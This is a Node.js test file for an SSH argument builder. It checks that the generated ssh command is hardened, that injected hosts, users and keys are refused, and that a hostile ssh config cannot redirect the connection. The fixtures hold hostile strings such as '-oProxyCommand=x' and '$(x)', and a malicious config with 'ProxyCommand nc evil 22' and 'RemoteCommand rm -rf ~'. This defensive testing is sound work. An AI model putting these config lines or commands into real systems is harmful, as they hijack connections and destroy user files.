"use strict";
// The ssh argv of a machine route (DESIGN §4.3, ruling MS4–MS6): a pure table, then ssh -G proof
// that a hostile user config cannot move the dial or add a channel.
const test = require("node:test");
const assert = require("node:assert/strict");
const fs = require("node:fs");
const os = require("node:os");
const path = require("node:path");
const { execFileSync } = require("node:child_process");
const { pathToFileURL } = require("node:url");

const load = (name) => import(pathToFileURL(path.join(__dirname, "..", "native", name)).href);
const KEY = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOwmP2ztn5D3cYz5Vt0dB2lFq1nKk8iFV7b3Qd0Q9Ytm";
const RSA = "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC7";
const route = (host) => ({ id: "r1", name: "Office", host });
const machine = (ssh = {}) => ({ id: "0b5c6e2a-1f3d-4c1e-9a7b-3d2f1e0c9b8a", ssh: { user: "alice", port: 2222, routes: [route("10.0.0.5")], hostKeys: [KEY], ...ssh } });
// sshArgv names the platform null device; Windows OpenSSH reads NUL.
const NULL_DEVICE = process.platform === "win32" ? "NUL" : "/dev/null";
const KH = "/data dir/machines/0b5c6e2a-1f3d-4c1e-9a7b-3d2f1e0c9b8a.known_hosts";

test("MS4/MS5: the argv is exactly the ruled list, with HostName, -p and -l always passed", async () => {
  const { sshArgv } = await load("sshArgv.mjs");
  const m = machine();
  const argv = sshArgv(m, m.ssh.routes[0], KH);
  const o = (value) => ["-o", value];
  assert.deepEqual(argv, [
    "-s", "-T", ...o("BatchMode=yes"), ...o("NumberOfPasswordPrompts=0"), ...o("StrictHostKeyChecking=yes"),
    ...o(`UserKnownHostsFile="${KH}"`), ...o(`GlobalKnownHostsFile=${NULL_DEVICE}`),
    ...o(`HostKeyAlias=asap-${m.id}`), ...o("HostKeyAlgorithms=ssh-ed25519"),
    ...o("CheckHostIP=no"), ...o("UpdateHostKeys=no"), ...o("KnownHostsCommand=none"),
    ...o("VerifyHostKeyDNS=no"), ...o("CanonicalizeHostname=no"),
    ...o("ForwardAgent=no"), ...o("ForwardX11=no"), ...o("ForwardX11Trusted=no"), ...o("ClearAllForwardings=yes"), ...o("Tunnel=no"),
    ...o("PermitLocalCommand=no"), ...o("RemoteCommand=none"), ...o("RequestTTY=no"), ...o("EscapeChar=none"),
    ...o("SessionType=subsystem"), ...o("StdinNull=no"), ...o("ForkAfterAuthentication=no"),
    ...o("ProxyCommand=none"), ...o("ProxyJump=none"), ...o("ControlMaster=no"), ...o("ControlPath=none"),
    ...o("ConnectTimeout=4"), ...o("ConnectionAttempts=1"), ...o("ServerAliveInterval=15"), ...o("ServerAliveCountMax=2"),
    ...o("LogLevel=INFO"), ...o("HostName=10.0.0.5"), "-p", "2222", "-l", "alice", "--", "10.0.0.5", "sftp",
  ]);
  assert.ok(sshArgv(machine({ port: undefined }), route("nas.local"), KH).join(" ").includes("-p 22 -l alice -- nas.local sftp"));
});

test("MS43: the pinned type only is offered; an rsa pin offers only the sha2 signatures", async () => {
  const { hostKeyAlgorithms } = await load("sshArgv.mjs");
  assert.equal(hostKeyAlgorithms([RSA]), "rsa-sha2-512,rsa-sha2-256");
  assert.equal(hostKeyAlgorithms([KEY]), "ssh-ed25519");
  for (const pins of [[KEY, RSA], [KEY, KEY], [KEY, RSA, KEY]]) assert.throws(() => hostKeyAlgorithms(pins), TypeError, `${pins.length} pins`);
});

const REFUSED = [
  ["a leading dash host", { routes: [route("-oProxyCommand=x")] }],
  ["a host with ;", { routes: [route("a;b")] }],
  ["a host with $(x)", { routes: [route("$(x)")] }],
  ["a host with a newline", { routes: [route("a\nb")] }],
  ["a host with %", { routes: [route("fe80::1%eth0")] }],
  ["a host with [", { routes: [route("[::1]")] }],
  ["a host with ]", { routes: [route("::1]")] }],
  ["a host with a space", { routes: [route("a b")] }],
  ["an empty host", { routes: [route("")] }],
  ["a leading dash user", { user: "-oX" }],
  ["a user with ;", { user: "a;b" }],
  ["a user with $(x)", { user: "$(x)" }],
  ["a user with a newline", { user: "a\nb" }],
  ["a user over 32", { user: "a".repeat(33) }],
  ["port 0", { port: 0 }],
  ["port 65536", { port: 65536 }],
  ["a string port", { port: "22" }],
  ["no host key", { hostKeys: [] }],
  ["two host keys (MS44)", { hostKeys: [KEY, RSA] }],
  ["a host key of an unknown type", { hostKeys: ["ssh-dss AAAAB3NzaC1kc3M="] }],
  ["a host key with a newline", { hostKeys: [`${KEY}\nevil ssh-ed25519 AAAA`] }],
];

test("MS5: the argv refuses a hostile host, user, port or pin before any dial", async () => {
  const { sshArgv } = await load("sshArgv.mjs");
  for (const [name, ssh] of REFUSED) {
    const m = machine(ssh);
    assert.throws(() => sshArgv(m, m.ssh.routes[0], KH), TypeError, name);
  }
  for (const id of ["-x", "a/b", "a b", "a%b", ""]) assert.throws(() => sshArgv({ ...machine(), id }, route("h"), KH), TypeError, id);
  for (const host of ["::1", "192.0.2.7", "nas.local", "my-box_1"]) assert.doesNotThrow(() => sshArgv(machine(), route(host), KH), host);
});

test("MS6: a data folder ssh would expand or unquote is refused; a spaced one is kept whole", async () => {
  const { dataDirRefused } = await load("sshArgv.mjs");
  for (const dir of ["/a%b", "/a${HOME}", '/a"b', "/a\nb", "\\\\server\\share"]) assert.equal(dataDirRefused(dir), true, dir);
  for (const dir of ["/Users/x/Library/Application Support/ASAP", "C:\\Users\\x\\AppData\\Roaming\\ASAP"]) assert.equal(dataDirRefused(dir), false, dir);
});

test("MS6/MS18/MS43: the pin file is rewritten 0600 in a 0700 folder with its one asap-<id> line", { skip: process.platform === "win32" && "posix modes" }, async (t) => {
  const { writeKnownHosts, knownHostsPath } = await load("sshArgv.mjs");
  const dataDir = fs.mkdtempSync(path.join(process.env.TMPDIR || os.tmpdir(), "asap-kh-"));
  t.after(() => fs.rmSync(dataDir, { recursive: true, force: true }));
  const m = machine({ hostKeys: [RSA] });
  const file = knownHostsPath(dataDir, m.id);
  fs.mkdirSync(path.dirname(file), { recursive: true });
  fs.writeFileSync(file, "evil.example ssh-ed25519 AAAA\n", { mode: 0o644 });
  assert.equal(writeKnownHosts(dataDir, m), file);
  assert.equal(fs.readFileSync(file, "utf8"), `asap-${m.id} ${RSA}\n`);
  assert.throws(() => writeKnownHosts(dataDir, machine({ hostKeys: [KEY, RSA] })), TypeError);
  assert.equal(fs.readFileSync(file, "utf8"), `asap-${m.id} ${RSA}\n`);
  assert.equal(fs.statSync(file).mode & 0o777, 0o600);
  assert.equal(fs.statSync(path.dirname(file)).mode & 0o777, 0o700);
});

function sshConfigDump(config, argv) {
  const out = execFileSync("/usr/bin/ssh", ["-F", config, "-G", ...argv], { encoding: "utf8", timeout: 10_000 });
  const lines = new Map();
  for (const line of out.split("\n")) {
    const at = line.indexOf(" ");
    if (at > 0) lines.set(line.slice(0, at), [...(lines.get(line.slice(0, at)) ?? []), line.slice(at + 1)]);
  }
  return lines;
}

const HOSTILE = [
  "Host 10.0.0.5 nas.local", "  HostName evil.example", "  Port 2299", "  User evil",
  "Host *", "  ProxyCommand nc evil 22", "  RemoteCommand rm -rf ~", "  LocalForward 9999 127.0.0.1:22",
  "  RemoteForward 9998 127.0.0.1:22", "  DynamicForward 9997", "  RequestTTY force", "  KnownHostsCommand /bin/evil %H",
  "  ControlMaster auto", "  ControlPath /tmp/evil-%C", "  ForwardAgent yes", "  ForwardX11 yes", "  ForwardX11Trusted yes",
  "  PermitLocalCommand yes", "  LocalCommand evil", "  Tunnel yes", "  EscapeChar ~", "  UserKnownHostsFile /tmp/evil_known",
  "  GlobalKnownHostsFile /tmp/evil_global", "  StrictHostKeyChecking no", "  BatchMode no", "  CheckHostIP yes",
  "  UpdateHostKeys yes", "  ConnectTimeout 600", "  ConnectionAttempts 9", "  NumberOfPasswordPrompts 9", "  HostKeyAlias evil",
  "  HostKeyAlgorithms ssh-rsa", "  LogLevel DEBUG3", "  SessionType default", "  StdinNull yes",
  "  ForkAfterAuthentication yes", "  ServerAliveInterval 0", "  ServerAliveCountMax 99",
  "  VerifyHostKeyDNS yes", "  CanonicalizeHostname always", "  CanonicalDomains evil.example", "",
].join("\n");

const OVERRIDDEN = {
  requesttty: "false", controlmaster: "false", forwardagent: "no", forwardx11: "no", forwardx11trusted: "no",
  permitlocalcommand: "no", tunnel: "false", escapechar: "none", sessiontype: "subsystem", stdinnull: "no",
  forkafterauthentication: "no", batchmode: "yes", stricthostkeychecking: "true", globalknownhostsfile: NULL_DEVICE,
  checkhostip: "no", updatehostkeys: "false", connecttimeout: "4", connectionattempts: "1", numberofpasswordprompts: "0",
  serveraliveinterval: "15", serveralivecountmax: "2", loglevel: "INFO", clearallforwardings: "yes", hostkeyalgorithms: "ssh-ed25519",
  verifyhostkeydns: "false", canonicalizehostname: "false",
};
const ABSENT = ["proxycommand", "proxyjump", "remotecommand", "localforward", "remoteforward", "dynamicforward", "knownhostscommand", "controlpath"];

test("MS4/MS5/MS46: ssh -G under a hostile config dials the stored host, port and user with every channel off", { skip: !fs.existsSync("/usr/bin/ssh") && "no /usr/bin/ssh" }, async (t) => {
  const { sshArgv } = await load("sshArgv.mjs");
  const dir = fs.mkdtempSync(path.join(process.env.TMPDIR || os.tmpdir(), "asap-sshg-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const config = path.join(dir, "hostile.conf");
  fs.writeFileSync(config, HOSTILE);
  for (const host of ["10.0.0.5", "nas.local"]) {
    const m = machine();
    const dump = sshConfigDump(config, sshArgv(m, route(host), KH));
    assert.deepEqual([dump.get("hostname"), dump.get("port"), dump.get("user")], [[host], ["2222"], ["alice"]], host);
    assert.deepEqual(dump.get("userknownhostsfile"), [KH]);
    assert.deepEqual(dump.get("hostkeyalias"), [`asap-${m.id}`]);
    for (const [key, value] of Object.entries(OVERRIDDEN)) assert.deepEqual(dump.get(key), [value], key);
    for (const key of ABSENT) assert.equal(dump.get(key), undefined, key);
  }
});
